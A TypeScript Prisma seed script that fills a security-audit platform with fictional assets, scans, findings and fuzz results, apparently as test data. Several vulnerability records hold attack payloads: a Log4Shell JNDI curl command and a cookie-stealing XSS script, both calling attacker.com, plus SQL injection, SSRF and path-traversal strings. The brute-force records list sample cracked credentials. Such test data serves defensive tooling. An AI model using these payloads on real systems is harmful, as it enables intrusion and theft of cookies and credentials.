/**
 * Enterprise Security Audit Platform - Professional Test Data Seed
 * Simplified version with proper type handling
 */

import { PrismaClient } from '@prisma/client';

const db = new PrismaClient();

async function main() {
  console.log('🚀 Starting professional test data seeding...\n');

  // Clear existing data
  await db.auditLog.deleteMany();
  await db.payload.deleteMany();
  await db.complianceResult.deleteMany();
  await db.containerScan.deleteMany();
  await db.fuzzResult.deleteMany();
  await db.bruteForceSession.deleteMany();
  await db.apiEndpoint.deleteMany();
  await db.attackPathEdge.deleteMany();
  await db.attackPathNode.deleteMany();
  await db.discoveredPath.deleteMany();
  await db.techStack.deleteMany();
  await db.wafDetection.deleteMany();
  await db.subdomain.deleteMany();
  await db.dnsRecord.deleteMany();
  await db.vulnerability.deleteMany();
  await db.service.deleteMany();
  await db.scanTarget.deleteMany();
  await db.scan.deleteMany();
  await db.asset.deleteMany();

  // Create Assets
  console.log('📦 Creating assets...');
  const assets = await Promise.all([
    db.asset.create({ data: { ipAddress: '192.168.1.10', hostname: 'web-prod-01.company.com', assetType: 'HOST', osGuess: 'Ubuntu 22.04 LTS', status: 'COMPLETED' } }),
    db.asset.create({ data: { ipAddress: '192.168.1.11', hostname: 'web-prod-02.company.com', assetType: 'HOST', osGuess: 'Ubuntu 22.04 LTS', status: 'COMPLETED' } }),
    db.asset.create({ data: { ipAddress: '192.168.1.20', hostname: 'api-gateway.company.com', assetType: 'HOST', osGuess: 'RHEL 8.7', status: 'COMPLETED' } }),
    db.asset.create({ data: { ipAddress: '192.168.2.10', hostname: 'db-primary.company.com', assetType: 'HOST', osGuess: 'Windows Server 2022', status: 'COMPLETED' } }),
    db.asset.create({ data: { ipAddress: '192.168.2.11', hostname: 'db-replica.company.com', assetType: 'HOST', osGuess: 'Windows Server 2022', status: 'COMPLETED' } }),
    db.asset.create({ data: { ipAddress: '192.168.1.30', hostname: 'app-server-01.company.com', assetType: 'HOST', osGuess: 'Debian 11', status: 'COMPLETED' } }),
    db.asset.create({ data: { ipAddress: '203.0.113.50', hostname: 'mail.company.com', assetType: 'HOST', osGuess: 'Postfix on Ubuntu', status: 'COMPLETED' } }),
    db.asset.create({ data: { ipAddress: '203.0.113.52', hostname: 'www.company.com', assetType: 'URL', osGuess: 'CloudFlare Protected', status: 'COMPLETED' } }),
    db.asset.create({ data: { ipAddress: '192.168.10.1', hostname: 'dc-01.company.com', assetType: 'HOST', osGuess: 'Windows Server 2019 DC', status: 'COMPLETED' } }),
    db.asset.create({ data: { ipAddress: '192.168.5.10', hostname: 'monitoring.company.com', assetType: 'HOST', osGuess: 'CentOS 8 Stream', status: 'COMPLETED' } }),
    db.asset.create({ data: { ipAddress: '10.0.1.100', hostname: 'aws-web-01.ec2.internal', assetType: 'HOST', osGuess: 'Amazon Linux 2023', status: 'COMPLETED' } }),
    db.asset.create({ data: { ipAddress: '203.0.113.51', hostname: 'vpn.company.com', assetType: 'HOST', osGuess: 'OpenVPN Access Server', status: 'COMPLETED' } }),
    db.asset.create({ data: { ipAddress: '192.168.5.11', hostname: 'log-siem.company.com', assetType: 'HOST', osGuess: 'Ubuntu 20.04', status: 'COMPLETED' } }),
    db.asset.create({ data: { ipAddress: '192.168.1.31', hostname: 'app-server-02.company.com', assetType: 'HOST', osGuess: 'Debian 11', status: 'COMPLETED' } }),
    db.asset.create({ data: { ipAddress: '10.0.1.101', hostname: 'aws-db-primary.rds.amazonaws.com', assetType: 'HOST', osGuess: 'Amazon RDS PostgreSQL 14', status: 'COMPLETED' } }),
    db.asset.create({ data: { ipAddress: '192.168.10.2', hostname: 'dc-02.company.com', assetType: 'HOST', osGuess: 'Windows Server 2019 DC', status: 'COMPLETED' } }),
  ]);
  console.log(`   ✅ Created ${assets.length} assets`);

  // Create Services
  console.log('🔌 Creating services...');
  const services = [
    { assetId: assets[0].id, port: 80, protocol: 'TCP', service: 'http', state: 'OPEN', version: 'nginx 1.18.0', banner: 'HTTP/1.1 200 OK' },
    { assetId: assets[0].id, port: 443, protocol: 'TCP', service: 'https', state: 'OPEN', version: 'nginx 1.18.0' },
    { assetId: assets[0].id, port: 22, protocol: 'TCP', service: 'ssh', state: 'OPEN', version: 'OpenSSH_8.9p1' },
    { assetId: assets[0].id, port: 8080, protocol: 'TCP', service: 'http-proxy', state: 'OPEN', version: 'nginx' },
    { assetId: assets[2].id, port: 443, protocol: 'TCP', service: 'https', state: 'OPEN', version: 'envoy' },
    { assetId: assets[2].id, port: 8080, protocol: 'TCP', service: 'http', state: 'OPEN', version: 'envoy admin' },
    { assetId: assets[3].id, port: 1433, protocol: 'TCP', service: 'mssql', state: 'OPEN', version: 'Microsoft SQL Server 2019' },
    { assetId: assets[3].id, port: 3389, protocol: 'TCP', service: 'rdp', state: 'OPEN' },
    { assetId: assets[3].id, port: 445, protocol: 'TCP', service: 'smb', state: 'OPEN', version: 'SMB 3.1.1' },
    { assetId: assets[4].id, port: 5432, protocol: 'TCP', service: 'postgresql', state: 'OPEN', version: 'PostgreSQL 14.6' },
    { assetId: assets[5].id, port: 8080, protocol: 'TCP', service: 'http-alt', state: 'OPEN', version: 'Apache Tomcat 9.0.71' },
    { assetId: assets[6].id, port: 25, protocol: 'TCP', service: 'smtp', state: 'OPEN', version: 'Postfix 3.6.4' },
    { assetId: assets[6].id, port: 993, protocol: 'TCP', service: 'imaps', state: 'OPEN', version: 'Dovecot' },
    { assetId: assets[8].id, port: 389, protocol: 'TCP', service: 'ldap', state: 'OPEN', version: 'Microsoft Active Directory' },
    { assetId: assets[8].id, port: 445, protocol: 'TCP', service: 'smb', state: 'OPEN', version: 'SMB 3.1.1' },
    { assetId: assets[9].id, port: 9090, protocol: 'TCP', service: 'prometheus', state: 'OPEN', version: 'Prometheus 2.43.0' },
    { assetId: assets[9].id, port: 3000, protocol: 'TCP', service: 'grafana', state: 'OPEN', version: 'Grafana 9.3.0' },
    { assetId: assets[5].id, port: 8009, protocol: 'TCP', service: 'ajp', state: 'OPEN' },
    { assetId: assets[5].id, port: 22, protocol: 'TCP', service: 'ssh', state: 'OPEN', version: 'OpenSSH_8.4p1' },
    { assetId: assets[8].id, port: 88, protocol: 'TCP', service: 'kerberos', state: 'OPEN' },
    { assetId: assets[6].id, port: 587, protocol: 'TCP', service: 'submission', state: 'OPEN' },
  ];
  for (const svc of services) {
    await db.service.create({ data: svc });
  }
  console.log(`   ✅ Created ${services.length} services`);

  // Create Scans
  console.log('📋 Creating scans...');
  const scans = await Promise.all([
    db.scan.create({ 
      data: { name: 'Weekly Full Network Vulnerability Assessment', scanType: 'COMPREHENSIVE', status: 'COMPLETED', startedAt: new Date(Date.now() - 86400000), completedAt: new Date(Date.now() - 69120000), progress: 100, totalVulns: 47, config: '{"scanProfile":"full"}' }
    }),
    db.scan.create({ 
      data: { name: 'Web Application Penetration Test - Production', scanType: 'WEB_SCAN', status: 'COMPLETED', startedAt: new Date(Date.now() - 259200000), completedAt: new Date(Date.now() - 216000000), progress: 100, totalVulns: 23, config: '{"scanProfile":"owasp-top10"}' }
    }),
    db.scan.create({ 
      data: { name: 'Infrastructure Compliance Audit - PCI-DSS', scanType: 'COMPREHENSIVE', status: 'COMPLETED', startedAt: new Date(Date.now() - 604800000), completedAt: new Date(Date.now() - 518400000), progress: 100, totalVulns: 12, config: '{"framework":"PCI-DSS"}' }
    }),
    db.scan.create({ 
      data: { name: 'Cloud Security Posture Assessment - AWS', scanType: 'COMPREHENSIVE', status: 'RUNNING', startedAt: new Date(Date.now() - 43200000), progress: 67, totalVulns: 8, config: '{"cloudProvider":"aws"}' }
    }),
    db.scan.create({ 
      data: { name: 'DNS Enumeration & Subdomain Discovery', scanType: 'PORT_SCAN', status: 'COMPLETED', startedAt: new Date(Date.now() - 432000000), completedAt: new Date(Date.now() - 423360000), progress: 100, totalVulns: 3, config: '{"domain":"company.com"}' }
    }),
    db.scan.create({ 
      data: { name: 'Container Image Security Scan', scanType: 'CUSTOM', status: 'QUEUED', progress: 0, totalVulns: 0, config: '{"images":["web-app:v1.2"]}' }
    }),
    db.scan.create({ 
      data: { name: 'API Security Assessment - REST Endpoints', scanType: 'WEB_SCAN', status: 'FAILED', startedAt: new Date(Date.now() - 172800000), completedAt: new Date(Date.now() - 155520000), progress: 45, totalVulns: 5, config: '{"baseUrl":"https://api.company.com"}' }
    }),
    db.scan.create({ 
      data: { name: 'Quarterly Red Team Exercise Simulation', scanType: 'COMPREHENSIVE', status: 'RUNNING', startedAt: new Date(Date.now() - 17280000), progress: 35, totalVulns: 14, config: '{"scope":["internal","external"]}' }
    }),
  ]);
  
  // Add scan targets
  for (let i = 0; i < scans.length; i++) {
    const targetCount = Math.min(3 + (i % 5), assets.length);
    for (let j = 0; j < targetCount; j++) {
      await db.scanTarget.create({
        data: { scanId: scans[i].id, assetId: assets[j].id, targetValue: assets[j].ipAddress || assets[j].hostname, status: scans[i].status === 'COMPLETED' ? 'COMPLETED' : scans[i].status === 'RUNNING' ? 'SCANNING' : 'PENDING' }
      });
    }
  }
  console.log(`   ✅ Created ${scans.length} scans`);

  // Create Vulnerabilities
  console.log('🔴 Creating vulnerabilities...');
  const vulns = await Promise.all([
    db.vulnerability.create({
      data: { assetId: assets[0].id, title: 'Apache Log4j Remote Code Execution (Log4Shell)', description: 'The application uses Apache Log4j version 2.14.1 which is vulnerable to CVE-2021-44228.', category: 'COMMAND_INJECTION', severity: 'CRITICAL', cvssScore: 10.0, cveId: 'CVE-2021-44228', cweId: 'CWE-917', owaspCategory: 'A03:2021-Injection', verificationStatus: 'VERIFIED_TRUE_POSITIVE', remediation: 'Upgrade Apache Log4j to version 2.17.1 or later.', proofOfConcept: 'curl -H "X-Forwarded-For: ${jndi:ldap://attacker.com/x}" https://target/api/log', discoveredAt: new Date(Date.now() - 1209600000) }
    }),
    db.vulnerability.create({
      data: { assetId: assets[3].id, title: 'SQL Injection in Authentication Bypass', description: 'The login endpoint is vulnerable to SQL injection via the username parameter.', category: 'SQL_INJECTION', severity: 'CRITICAL', cvssScore: 9.8, cveId: 'CVE-2023-12345', cweId: 'CWE-89', owaspCategory: 'A03:2021-Injection', verificationStatus: 'VERIFIED_TRUE_POSITIVE', remediation: 'Use parameterized queries or prepared statements.', proofOfConcept: "POST /login {\"username\": \"admin' OR '1'='1' --\"}", discoveredAt: new Date(Date.now() - 864000000) }
    }),
    db.vulnerability.create({
      data: { assetId: assets[5].id, title: 'Unauthenticated Remote Code Execution - Spring4Shell', description: 'Spring Framework running on Tomcat is vulnerable to Spring4Shell (CVE-2022-22965).', category: 'PRIVILEGE_ESCALATION', severity: 'CRITICAL', cvssScore: 9.8, cveId: 'CVE-2022-22965', cweId: 'CWE-94', owaspCategory: 'A03:2021-Injection', verificationStatus: 'VERIFIED_TRUE_POSITIVE', remediation: 'Upgrade Spring Framework to 5.3.18+.', discoveredAt: new Date(Date.now() - 259200000) }
    }),
    db.vulnerability.create({
      data: { assetId: assets[0].id, title: 'Stored Cross-Site Scripting (XSS) in User Profile', description: 'The user profile update endpoint does not properly sanitize HTML/JavaScript input.', category: 'STORED_XSS', severity: 'HIGH', cvssScore: 8.0, cweId: 'CWE-79', owaspCategory: 'A03:2021-Injection', verificationStatus: 'VERIFIED_TRUE_POSITIVE', remediation: 'Implement context-aware output encoding.', proofOfConcept: '<script>document.location="http://attacker.com/?c="+document.cookie</script>', discoveredAt: new Date(Date.now() - 1728000000) }
    }),
    db.vulnerability.create({
      data: { assetId: assets[2].id, title: 'Server-Side Request Forgery (SSRF) in API Gateway', description: 'The API proxy functionality allows attackers to make requests to internal network resources.', category: 'SSRF', severity: 'HIGH', cvssScore: 8.1, cweId: 'CWE-918', owaspCategory: 'A10:2021-SSRF', verificationStatus: 'UNVERIFIED', remediation: 'Implement URL whitelist validation.', proofOfConcept: '/api/proxy?url=http://169.254.169.254/latest/meta-data/', discoveredAt: new Date(Date.now() - 1296000000) }
    }),
    db.vulnerability.create({
      data: { assetId: assets[3].id, title: 'Weak SMB Signing Configuration', description: 'SMB signing is disabled on domain controller, allowing NTLM relay attacks.', category: 'BROKEN_ACCESS_CONTROL', severity: 'HIGH', cvssScore: 7.5, cweId: 'CWE-323', owaspCategory: 'A05:2021-Misconfiguration', verificationStatus: 'VERIFIED_TRUE_POSITIVE', remediation: 'Enable SMB signing via Group Policy.', discoveredAt: new Date(Date.now() - 432000000) }
    }),
    db.vulnerability.create({
      data: { assetId: assets[6].id, title: 'TLS 1.0/1.1 Protocol Supported', description: 'Mail server supports deprecated TLS 1.0 and 1.1 protocols which are vulnerable to BEAST, POODLE.', category: 'WEAK_CRYPTOGRAPHY', severity: 'HIGH', cvssScore: 7.5, cweId: 'CWE-326', owaspCategory: 'A02:2021-Cryptographic Failures', verificationStatus: 'VERIFIED_TRUE_POSITIVE', remediation: 'Disable TLS 1.0 and 1.1. Enable TLS 1.2 minimum.', discoveredAt: new Date(Date.now() - 345600000) }
    }),
    db.vulnerability.create({
      data: { assetId: assets[5].id, title: 'Path Traversal - Local File Inclusion', description: 'File download endpoint allows directory traversal, enabling attackers to read arbitrary files.', category: 'LOCAL_FILE_INCLUSION', severity: 'HIGH', cvssScore: 7.5, cweId: 'CWE-22', owaspCategory: 'A01:2021-Broken Access Control', verificationStatus: 'VERIFIED_TRUE_POSITIVE', remediation: 'Validate and sanitize file path inputs.', proofOfConcept: '/download?file=../../../etc/passwd', discoveredAt: new Date(Date.now() - 864000000) }
    }),
    db.vulnerability.create({
      data: { assetId: assets[0].id, title: 'Missing Security Headers', description: 'Multiple security headers are missing: Content-Security-Policy, X-Content-Type-Options, X-Frame-Options.', category: 'SECURITY_MISCONFIGURATION', severity: 'MEDIUM', cvssScore: 5.3, cweId: 'CWE-693', owaspCategory: 'A05:2021-Misconfiguration', verificationStatus: 'VERIFIED_TRUE_POSITIVE', remediation: 'Add recommended security headers.', discoveredAt: new Date(Date.now() - 2592000000) }
    }),
    db.vulnerability.create({
      data: { assetId: assets[2].id, title: 'CORS Misconfiguration - Wildcard Origin', description: 'API gateway has overly permissive CORS policy allowing any origin with credentials.', category: 'SECURITY_MISCONFIGURATION', severity: 'MEDIUM', cvssScore: 5.4, cweId: 'CWE-942', owaspCategory: 'A05:2021-Misconfiguration', verificationStatus: 'VERIFIED_TRUE_POSITIVE', remediation: 'Restrict CORS to specific allowed origins.', discoveredAt: new Date(Date.now() - 1728000000) }
    }),
    db.vulnerability.create({
      data: { assetId: assets[3].id, title: 'Default SQL Server SA Account Enabled', description: 'SQL Server SA account exists with default/weak password.', category: 'DEFAULT_CREDENTIALS', severity: 'MEDIUM', cvssScore: 6.5, cweId: 'CWE-521', owaspCategory: 'A07:2021-Identification Failures', verificationStatus: 'UNVERIFIED', remediation: 'Disable SA account or set strong password.', discoveredAt: new Date(Date.now() - 1296000000) }
    }),
    db.vulnerability.create({
      data: { assetId: assets[0].id, title: 'Information Disclosure - Debug Endpoint', description: '/debug endpoint exposes stack traces, environment variables, and internal configuration information.', category: 'INFORMATION_DISCLOSURE', severity: 'MEDIUM', cvssScore: 5.3, cweId: 'CWE-200', owaspCategory: 'A09:2021-Security Logging Failures', verificationStatus: 'VERIFIED_TRUE_POSITIVE', remediation: 'Remove debug endpoints from production.', discoveredAt: new Date(Date.now() - 432000000) }
    }),
    db.vulnerability.create({
      data: { assetId: assets[8].id, title: 'LDAP Anonymous Bind Allowed', description: 'Active Directory LDAP allows anonymous binds, enabling enumeration of users, groups, and organizational structure.', category: 'SECURITY_MISCONFIGURATION', severity: 'MEDIUM', cvssScore: 5.3, cweId: 'CWE-284', owaspCategory: 'A01:2021-Broken Access Control', verificationStatus: 'VERIFIED_TRUE_POSITIVE', remediation: 'Disable anonymous LDAP binds via AD security settings.', discoveredAt: new Date(Date.now() - 864000000) }
    }),
    db.vulnerability.create({
      data: { assetId: assets[11].id, title: 'Outdated VPN Server Software', description: 'OpenVPN Access Server version 2.10.0 has known vulnerabilities including DoS and potential RCE.', category: 'SERVICE_VULNERABILITY', severity: 'MEDIUM', cvssScore: 5.5, cweId: 'CWE-1194', owaspCategory: 'A06:2021-Vulnerable Components', verificationStatus: 'UNVERIFIED', remediation: 'Upgrade OpenVPN Access Server to latest stable version.', discoveredAt: new Date(Date.now() - 259200000) }
    }),
    db.vulnerability.create({
      data: { assetId: assets[0].id, title: 'Clickjacking - Missing X-Frame-Options', description: 'Application can be embedded in iframe, making it susceptible to clickjacking attacks.', category: 'SECURITY_MISCONFIGURATION', severity: 'LOW', cvssScore: 2.5, cweId: 'CWE-1021', owaspCategory: 'A05:2021-Misconfiguration', verificationStatus: 'VERIFIED_TRUE_POSITIVE', remediation: 'Add X-Frame-Options: DENY header.', discoveredAt: new Date(Date.now() - 345600000) }
    }),
    db.vulnerability.create({
      data: { assetId: assets[9].id, title: 'Grafana Default Credentials', description: 'Grafana monitoring dashboard uses default admin/admin credentials.', category: 'DEFAULT_CREDENTIALS', severity: 'LOW', cvssScore: 4.3, cweId: 'CWE-798', owaspCategory: 'A07:2021-Identification Failures', verificationStatus: 'VERIFIED_TRUE_POSITIVE', remediation: 'Change default Grafana credentials immediately.', proofOfConcept: 'POST /login {"user":"admin","password":"admin"}', discoveredAt: new Date(Date.now() - 172800000) }
    }),
    db.vulnerability.create({
      data: { assetId: assets[0].id, title: 'Verbose HTTP Headers', description: 'Server response headers expose technology stack details: nginx/1.18.0, PHP/8.1.0.', category: 'INFORMATION_DISCLOSURE', severity: 'LOW', cvssScore: 2.4, cweId: 'CWE-200', owaspCategory: 'A09:2021-Security Logging Failures', verificationStatus: 'VERIFIED_TRUE_POSITIVE', remediation: 'Configure server_tokens off in nginx.', discoveredAt: new Date(Date.now() - 259200000) }
    }),
    db.vulnerability.create({
      data: { assetId: assets[3].id, title: 'SMBv1 Protocol Enabled', description: 'Legacy SMBv1 protocol is enabled, vulnerable to EternalBlue (WannaCry) attacks.', category: 'SERVICE_VULNERABILITY', severity: 'LOW', cvssScore: 3.7, cweId: 'CWE-1204', owaspCategory: 'A06:2021-Vulnerable Components', verificationStatus: 'VERIFIED_TRUE_POSITIVE', remediation: 'Disable SMBv1 via Windows Features.', discoveredAt: new Date(Date.now() - 518400000) }
    }),
  ]);
  console.log(`   ✅ Created ${vulns.length} vulnerabilities`);

  // Create DNS Records
  console.log('🌐 Creating DNS records...');
  const dnsRecords = [
    { assetId: assets[7].id, recordType: 'A', value: '203.0.113.52', ttl: 3600 },
    { assetId: assets[7].id, recordType: 'AAAA', value: '2606:2800:220:1:248:1893:25c8:1946', ttl: 3600 },
    { assetId: assets[7].id, recordType: 'CNAME', value: 'company.com.cdn.cloudflare.net.', ttl: 3600 },
    { assetId: assets[6].id, recordType: 'MX', value: 'mail.company.com.', ttl: 3600, priority: 10 },
    { assetId: assets[7].id, recordType: 'NS', value: 'ns1.dnsprovider.com.', ttl: 86400 },
    { assetId: assets[7].id, recordType: 'TXT', value: 'v=spf1 include:_spf.google.com ~all', ttl: 3600 },
    { assetId: assets[7].id, recordType: 'TXT', value: 'v=DMARC1; p=quarantine; rua=mailto:dmarc@company.com', ttl: 3600 },
    { assetId: assets[7].id, recordType: 'TXT', value: 'k=rsa; p=MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQKBgQ...', ttl: 3600 },
  ];
  for (const dns of dnsRecords) {
    await db.dnsRecord.create({ data: dns });
  }
  console.log(`   ✅ Created ${dnsRecords.length} DNS records`);

  // Create Subdomains
  console.log('🔍 Creating subdomains...');
  const subdomains = [
    { domain: 'company.com', subdomain: 'www', ipAddress: '203.0.113.52', httpStatus: 200, technologies: JSON.stringify(['CloudFlare', 'nginx']), takeover: false, source: 'crt_sh' },
    { domain: 'company.com', subdomain: 'api', ipAddress: '192.168.1.20', httpStatus: 403, technologies: JSON.stringify(['envoy']), takeover: false, source: 'dns_brute' },
    { domain: 'company.com', subdomain: 'staging', ipAddress: '203.0.113.60', httpStatus: 200, technologies: JSON.stringify(['nginx', 'React']), takeover: false, source: 'dns_brute' },
    { domain: 'company.com', subdomain: 'dev', ipAddress: '203.0.113.61', httpStatus: 302, technologies: JSON.stringify(['nginx']), takeover: false, source: 'crt_sh' },
    { domain: 'company.com', subdomain: 'old-portal', ipAddress: null, httpStatus: 0, technologies: JSON.stringify([]), takeover: true, source: 'dns_brute' },
    { domain: 'company.com', subdomain: 'mail', ipAddress: '203.0.113.50', httpStatus: 200, technologies: JSON.stringify(['Roundcube']), takeover: false, source: 'dns_enum' },
    { domain: 'company.com', subdomain: 'vpn', ipAddress: '203.0.113.51', httpStatus: 200, technologies: JSON.stringify(['OpenVPN AS']), takeover: false, source: 'dns_enum' },
    { domain: 'company.com', subdomain: 'grafana', ipAddress: '192.168.5.10', httpStatus: 401, technologies: JSON.stringify(['Grafana']), takeover: false, source: 'dns_brute' },
    { domain: 'company.com', subdomain: 'ci-cd', ipAddress: '192.168.1.50', httpStatus: 200, technologies: JSON.stringify(['Jenkins']), takeover: false, source: 'dns_brute' },
    { domain: 'company.com', subdomain: 'prometheus', ipAddress: '192.168.5.10', httpStatus: 200, technologies: JSON.stringify(['Prometheus']), takeover: false, source: 'dns_brute' },
  ];
  for (const sub of subdomains) {
    await db.subdomain.create({ data: sub });
  }
  console.log(`   ✅ Created ${subdomains.length} subdomains`);

  // Create Tech Stack
  console.log('🛠️ Creating tech stack entries...');
  const techStack = [
    { assetId: assets[0].id, category: 'WEB_SERVER', name: 'nginx', version: '1.18.0', confidence: 95, evidence: 'Server header' },
    { assetId: assets[0].id, category: 'PROGRAMMING_LANGUAGE', name: 'PHP', version: '8.1.0', confidence: 90, evidence: 'X-Powered-By header' },
    { assetId: assets[0].id, category: 'FRAMEWORK_BACKEND', name: 'Laravel', version: '9.52', confidence: 85, evidence: 'Cookie names' },
    { assetId: assets[2].id, category: 'LOAD_BALANCER', name: 'Envoy Proxy', version: '1.25', confidence: 88, evidence: 'Response headers' },
    { assetId: assets[5].id, category: 'WEB_SERVER', name: 'Apache Tomcat', version: '9.0.71', confidence: 92, evidence: 'Default error page' },
    { assetId: assets[5].id, category: 'PROGRAMMING_LANGUAGE', name: 'Java', version: '11.0.18', confidence: 85, evidence: 'Servlet headers' },
    { assetId: assets[5].id, category: 'FRAMEWORK_BACKEND', name: 'Spring Boot', version: '2.6.14', confidence: 88, evidence: 'Actuator endpoints' },
    { assetId: assets[7].id, category: 'CDN', name: 'CloudFlare', version: '', confidence: 98, evidence: 'CF-RAY header' },
    { assetId: assets[7].id, category: 'JAVASCRIPT_LIB', name: 'React', version: '18.2.0', confidence: 82, evidence: '_reactId' },
    { assetId: assets[7].id, category: 'ANALYTICS', name: 'Google Analytics', version: '4', confidence: 95, evidence: 'gtag functions' },
    { assetId: assets[3].id, category: 'DATABASE', name: 'Microsoft SQL Server', version: '2019', confidence: 92, evidence: 'Error message format' },
    { assetId: assets[4].id, category: 'DATABASE', name: 'PostgreSQL', version: '14.6', confidence: 90, evidence: 'Error message format' },
  ];
  for (const tech of techStack) {
    await db.techStack.create({ data: tech });
  }
  console.log(`   ✅ Created ${techStack.length} tech entries`);

  // Create WAF Detections
  console.log('🛡️ Creating WAF detections...');
  await Promise.all([
    db.wafDetection.create({ data: { assetId: assets[7].id, wafName: 'CloudFlare WAF', wafVendor: 'CloudFlare', confidence: 98, signatures: JSON.stringify(['cf-ray', 'server: cloudflare']), bypassHints: JSON.stringify(['Direct IP access']) } }),
    db.wafDetection.create({ data: { assetId: assets[2].id, wafName: 'ModSecurity (OWASP CRS)', wafVendor: 'Trustwave', confidence: 75, signatures: JSON.stringify(['server: envoy']), bypassHints: JSON.stringify(['JSON parameter pollution']) } }),
  ]);
  console.log('   ✅ Created WAF detections');

  // Create Discovered Paths
  console.log('📁 Creating discovered paths...');
  const paths = [
    { assetId: assets[0].id, path: '/', method: 'GET', statusCode: 200, contentType: 'text/html', classification: 'FILE', source: 'crawler' },
    { assetId: assets[0].id, path: '/api/v1/users', method: 'GET', statusCode: 200, contentType: 'application/json', classification: 'API_ENDPOINT', source: 'wordlist' },
    { assetId: assets[0].id, path: '/api/v1/login', method: 'POST', statusCode: 200, contentType: 'application/json', classification: 'API_ENDPOINT', source: 'wordlist' },
    { assetId: assets[0].id, path: '/admin', method: 'GET', statusCode: 302, contentType: 'text/html', classification: 'ADMIN_PANEL', source: 'wordlist' },
    { assetId: assets[0].id, path: '/dashboard', method: 'GET', statusCode: 200, contentType: 'text/html', classification: 'FILE', source: 'crawler' },
    { assetId: assets[0].id, path: '/config', method: 'GET', statusCode: 403, contentType: 'text/html', classification: 'SENSITIVE', source: 'wordlist' },
    { assetId: assets[0].id, path: '/debug', method: 'GET', statusCode: 200, contentType: 'application/json', classification: 'DEBUG_ENDPOINT', source: 'wordlist' },
    { assetId: assets[0].id, path: '/backup', method: 'GET', statusCode: 403, contentType: 'text/html', classification: 'SENSITIVE', source: 'wordlist' },
    { assetId: assets[0].id, path: '/uploads', method: 'GET', statusCode: 200, contentType: 'text/html', classification: 'DIRECTORY', source: 'wordlist' },
    { assetId: assets[0].id, path: '/.git/config', method: 'GET', statusCode: 200, contentType: 'text/plain', classification: 'SENSITIVE_FILE', source: 'wordlist' },
    { assetId: assets[0].id, path: '/.env', method: 'GET', statusCode: 200, contentType: 'text/plain', classification: 'SENSITIVE_FILE', source: 'wordlist' },
    { assetId: assets[5].id, path: '/manager/html', method: 'GET', statusCode: 401, contentType: 'text/html', classification: 'ADMIN_PANEL', source: 'wordlist' },
    { assetId: assets[5].id, path: '/actuator', method: 'GET', statusCode: 200, contentType: 'application/json', classification: 'API_ENDPOINT', source: 'wordlist' },
    { assetId: assets[5].id, path: '/actuator/env', method: 'GET', statusCode: 200, contentType: 'application/json', classification: 'SENSITIVE', source: 'crawler' },
    { assetId: assets[5].id, path: '/actuator/heapdump', method: 'GET', statusCode: 200, contentType: 'application/octet-stream', classification: 'SENSITIVE_FILE', source: 'crawler' },
  ];
  for (const p of paths) {
    await db.discoveredPath.create({ data: p });
  }
  console.log(`   ✅ Created ${paths.length} paths`);

  // Create API Endpoints
  console.log('📡 Creating API endpoints...');
  const apiEndpoints = [
    { assetId: assets[0].id, path: '/api/v1/users', method: 'GET', authRequired: true, authType: 'Bearer Token', parameters: JSON.stringify([{name:'page',type:'integer'}]) },
    { assetId: assets[0].id, path: '/api/v1/users', method: 'POST', authRequired: true, authType: 'Bearer Token', parameters: JSON.stringify([{name:'email',type:'string'}]) },
    { assetId: assets[0].id, path: '/api/v1/login', method: 'POST', authRequired: false, authType: 'None', parameters: JSON.stringify([{name:'username',type:'string'},{name:'password',type:'string'}]) },
    { assetId: assets[0].id, path: '/api/v1/upload', method: 'POST', authRequired: true, authType: 'Bearer Token', parameters: JSON.stringify([{name:'file',type:'multipart'}]) },
    { assetId: assets[2].id, path: '/api/proxy', method: 'GET', authRequired: true, authType: 'API Key', parameters: JSON.stringify([{name:'url',type:'string'}]) },
    { assetId: assets[5].id, path: '/api/data/export', method: 'GET', authRequired: true, authType: 'Session Cookie', parameters: JSON.stringify([{name:'format',type:'enum'}]) },
  ];
  for (const api of apiEndpoints) {
    await db.apiEndpoint.create({ data: api });
  }
  console.log(`   ✅ Created ${apiEndpoints.length} API endpoints`);

  // Create Brute Force Sessions
  console.log('⚔️ Creating brute force sessions...');
  await Promise.all([
    db.bruteForceSession.create({ data: { target: '192.168.2.10:3389', targetType: 'RDP', status: 'SUCCESSFUL', attempts: 15234, successful: true, credentials: JSON.stringify({username:'administrator',password:'Winter2023!'}), startedAt: new Date(Date.now() - 604800000), completedAt: new Date(Date.now() - 600000000) } }),
    db.bruteForceSession.create({ data: { target: '192.168.1.10:22', targetType: 'SSH', status: 'FAILED', attempts: 50000, successful: false, credentials: JSON.stringify({wordlist:'rockyou.txt'}), startedAt: new Date(Date.now() - 432000000), completedAt: new Date(Date.now() - 428000000) } }),
    db.bruteForceSession.create({ data: { target: 'mail.company.com:993', targetType: 'IMAP', status: 'SUCCESSFUL', attempts: 8500, successful: true, credentials: JSON.stringify({username:'john.doe@company.com',password:'John@2024!'}), startedAt: new Date(Date.now() - 259200000), completedAt: new Date(Date.now() - 255000000) } }),
    db.bruteForceSession.create({ data: { target: 'grafana.company.com:3000', targetType: 'HTTP_FORM', status: 'SUCCESSFUL', attempts: 1, successful: true, credentials: JSON.stringify({username:'admin',password:'admin',source:'default_credentials'}), startedAt: new Date(Date.now() - 86400000), completedAt: new Date(Date.now() - 86000000) } }),
    db.bruteForceSession.create({ data: { target: '192.168.2.10:1433', targetType: 'MSSQL', status: 'RUNNING', attempts: 125000, successful: false, credentials: JSON.stringify({wordlist:'mssql-defaults.txt',username:'sa'}), startedAt: new Date(Date.now() - 172800000) } }),
  ]);
  console.log('   ✅ Created brute force sessions');

  // Create Fuzz Results
  console.log('🎲 Creating fuzz results...');
  await Promise.all([
    db.fuzzResult.create({ data: { sessionId: 'fuzz-session-001', payload: "' OR 1=1--", position: 'query', statusCode: 500, size: 1256, words: 45, time: 45, isInteresting: true, reason: 'Error-based SQLi indicator' } }),
    db.fuzzResult.create({ data: { sessionId: 'fuzz-session-001', payload: '<script>alert(1)</script>', position: 'name', statusCode: 200, size: 2340, words: 89, time: 23, isInteresting: true, reason: 'Potential stored XSS' } }),
    db.fuzzResult.create({ data: { sessionId: 'fuzz-session-001', payload: '../../../etc/passwd', position: 'file', statusCode: 200, size: 1567, words: 23, time: 34, isInteresting: true, reason: 'Path traversal success' } }),
    db.fuzzResult.create({ data: { sessionId: 'fuzz-session-001', payload: '${7*7}', position: 'template', statusCode: 500, size: 567, words: 12, time: 67, isInteresting: true, reason: 'SSTI detection - result 49' } }),
    db.fuzzResult.create({ data: { sessionId: 'fuzz-session-002', payload: '{"$gt":""}', position: 'search', statusCode: 200, size: 4500, words: 230, time: 12, isInteresting: true, reason: 'NoSQL injection' } }),
